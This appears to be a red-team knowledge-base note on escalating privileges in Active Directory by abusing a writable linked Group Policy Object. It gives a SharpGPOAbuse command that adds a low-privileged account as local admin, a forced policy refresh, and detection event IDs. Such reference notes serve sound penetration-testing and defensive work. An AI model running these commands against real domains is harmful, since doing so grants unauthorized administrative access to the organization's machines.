---
note_id: AD-4A-01
title: "GPO abuse (writable linked policy)"
type: technique
phase: privesc
mitre: [T1484.001]
impact_tier: standard
state_modifying: true
tools: [sharpgpoabuse, gpoddity]
canvas_node_id: 2f674673ac74
tags: [active-directory, technique, phase/privesc, mitre/T1484.001, state-modifying]
---

# GPO abuse (writable linked policy)

> [!warning] Operational Safety (State-Modifying)
> This technique modifies Active Directory state (ACLs, attributes, objects, or templates). Snapshot or record the original state before execution and restore it immediately after verification.

**MITRE:** `T1484.001`  |  **Phase:** `privesc`  |  **Tools:** `sharpgpoabuse`, `gpoddity`
> **Detection:** GPO edit events; new scheduled-task GPO content.

---

### Affected object / attribute
**Group Policy Container** (`groupPolicyContainer`) and **SYSVOL** GPO files.

### Concept (deep)
Edit a GPO linked to OUs containing privileged users/computers → push **scheduled task**, **script**, or **local admin**. Applies at next refresh (90 min ± jitter).

### Commands
```powershell
# ── Add local admin via GPO ─────────────────────────────────────────
SharpGPOAbuse.exe --AddLocalAdmin --UserAccount lowpriv \
  --GPOName "Vulnerable GPO"

# ── Force policy refresh on target ──────────────────────────────────
gpupdate /force
```

### Detection
**5136** on `groupPolicyContainer`; **4688** `schtasks`/`sc` spawned by `gpscript`; compare GPO versions against baseline.

---

## Connections
- **Parent MOC:** [[04a - ACL, GPO, DNS & Sites Abuse]]
- **Downstream / Next Steps:** [[ResetNightmare]] *(GPO task)*
- **Tools Used:** [[SharpGPOAbuse]], [[GPOddity]]
- **Visual Map:** [[AD.canvas]]
